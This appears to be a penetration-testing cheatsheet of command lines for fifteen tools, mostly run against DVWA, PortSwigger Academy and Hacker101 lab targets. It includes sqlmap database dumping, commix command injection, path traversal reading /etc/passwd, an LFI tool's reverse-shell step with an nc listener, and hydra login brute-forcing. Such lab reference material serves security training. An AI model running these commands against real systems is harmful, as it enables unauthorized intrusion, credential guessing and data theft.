# Pentest Tools Cheatsheet

## Table of Contents
1. [Burp Suite](#1-burp-suite)
2. [Amass](#2-amass)
3. [Osmedeus](#3-osmedeus)
4. [Katana](#4-katana)
5. [Dirb](#5-dirb)
6. [Ffuf](#6-ffuf)
7. [Nikto](#7-nikto)
8. [Nessus Scanner](#8-nessus-scanner)
9. [Nuclei](#9-nuclei)
10. [Dalfox](#10-dalfox)
11. [Sqlmap](#11-sqlmap)
12. [Commix](#12-commix)
13. [Dotdotpwn](#13-dotdotpwn)
14. [LFISuite](#14-lfisuite)
15. [Hydra](#15-hydra)

---

## 1. Burp Suite
GUI-based intercepting proxy — captures and modifies HTTP requests/responses, used for manual testing, repeater, intruder, etc.

---

## 2. Amass
**Active:**
```
amass enum -active -d example.com,test.com,target.org
```

**Passive:**
```
amass enum -passive -d example.com,test.com,target.org
```

---

## 3. Osmedeus
```
osmedeus scan -t sample.com -f extensive
```
Idea: Automated recon/scanning framework — runs a full pipeline of recon workflows against a target.

---

## 4. Katana
```
katana -u "http://192.168.1.10" -H "Cookie: PHPSESSID=nnibls7dak1losghr7q6hbt6j6; security=low" -rl 5 -delay 1 -timeout 30 -d 5 -headless
```
Idea: Web crawler — walks through all links on the site and extracts pages/parameters.

---

## 5. Dirb
```
dirb http://192.168.1.10 -H "Cookie: PHPSESSID=nnibls7dak1losghr7q6hbt6j6; security=low"
```
Idea: Brute-forces hidden directories/files on the server.

---

## 6. Ffuf
```
ffuf -u "http://192.168.1.10/vulnerabilities/xss_r/?name=FUZZ" -w testlist.txt -H "Cookie: PHPSESSID=nnibls7dak1losghr7q6hbt6j6; security=low" -mc 200 -t 20
```
Idea: General-purpose fuzzer (params, dirs, values) with response filtering.

**Match Options** (show only these responses)
| Flag | Purpose |
|------|---------|
| `-mc` | Match by HTTP status code |
| `-ml` | Match by number of lines |
| `-mr` | Match by regex pattern |
| `-ms` | Match by response size (bytes) |
| `-mw` | Match by word count |

**Filter Options** (hide these responses / clear false positives)
| Flag | Purpose |
|------|---------|
| `-fc` | Filter by HTTP status code |
| `-fl` | Filter by number of lines |
| `-fr` | Filter by regex pattern |
| `-fs` | Filter by response size (bytes) |
| `-fw` | Filter by word count |

**Speed Options** (hardware-safe / low CPU usage)
| Flag | Purpose |
|------|---------|
| `-t 10` | Low thread count to reduce CPU usage |
| `-rate 10` | Limit to exactly 10 requests/sec |

---

## 7. Nikto
```
nikto -h "http://target.com" -C all
```
Idea: Automated web server scanner — checks for outdated software, dangerous files, misconfigurations, and common vulnerabilities. `-C all` also checks all CGI directories.

---

## 8. Nessus Scanner
Not command-line — it has a web GUI.

1. **Start the service**
   ```
   sudo systemctl start nessusd
   ```
2. **Open the interface**
   `https://localhost:8834` (login or create account on first use)
3. **Create a new scan** → click **New Scan**, choose a type:
   - **Basic Network Scan** → general full check
   - **Advanced Scan** → full manual control
   - **Web Application Tests** → made for websites
4. **Set the target** (Targets field):
   ```
   192.168.1.10
   ```
   or a range:
   ```
   192.168.1.0/24
   ```
5. **Run** → click **Save**, then **Launch**.
6. **Read results** — vulnerabilities sorted by severity: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low, ⚪ Info. Each includes explanation, CVE (if any), and remediation.

Idea: Full vulnerability scanner — usually used early in a pentest to get a general picture of weaknesses before manual exploitation with other tools.

---

## 9. Nuclei
```
nuclei -u "http://192.168.1.10/vulnerabilities/xss_r/?name=Magdy" -t temp.yaml -headless -silent -stats -rl 30 -bs 10
```
Idea: Scans the target against ready-made templates to detect known vulnerabilities automatically.

---

## 10. Dalfox
```
dalfox url "http://192.168.1.10/vulnerabilities/xss_r/?name=Magdy" -X "GET" -H "Cookie: PHPSESSID=nnibls7dak1losghr7q6hbt6j6; security=low" --timeout 60 --delay 10
```
Idea: Automated XSS detection and exploitation.

---

## 11. Sqlmap
```
sqlmap -u "http://192.168.1.10/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="PHPSESSID=nnibls7dak1losghr7q6hbt6j6; security=low" --level=5 --risk=3 --batch -D dvwa --tables
```
Idea: Automated SQL Injection detection and exploitation, including dumping database data.

---

## 12. Commix
```
python commix.py -u "http://192.168.1.10/vulnerabilities/exec/" --data="ip=1.1.1.1&submit=submit" --headers="Cookie: PHPSESSID=nnibls7dak1losghr7q6hbt6j6; security=low" --method=POST --level=3 --batch
```
Idea: Automated OS command injection detection and exploitation.

---

## 13. Dotdotpwn
```
dotdotpwn -m http-url -u 'https://0a0900d1039ef266805b6ca5006500cc.web-security-academy.net/image?filename=TRAVERSAL' -f '/etc/passwd' -d 6 -k 'root:' -b
```
Idea: Automated directory/path traversal fuzzer.

---

## 14. LFISuite
```
python lfisuite.py
```
Idea: Interactive LFI scanner/exploit tool — launch it, enter the target URL, then pick from a menu (File Read, PHP Filter, Log Poisoning, Auto-Hack...). Auto-Hack tries all vectors automatically, and if it gets a shell, type `reverseshell` (with a listener ready: `nc -lvp 4444`) to upgrade it.

---

## 15. Hydra
```
hydra -l admin -P passes.txt 'http-get-form://192.168.1.10/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie: PHPSESSID=u609j7ku7kakjh53bomt711p22; security=low:F=Username and/or password incorrect.' -V
```
```
hydra -l test -P passes.txt 84b237a6325cccae43df1c33e44f9694.ctf.hacker101.com http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid" -m "Cookie: _gid=GA1.2.722017567.1764010890; _ga_W62NXF3JMB=GS2.1.s1764051135$o27$g1$t1764051280$j51$l0$h0; _ga=GA1.1.767889648.1762242288; session=eyJjYXJ0IjpbXX0.aSTrNg.ezQWBu1hx-zmB5oO4NtbGsl_JzU" -f -t 10
```
Idea: Online brute-force tool for login forms (and other protocols).
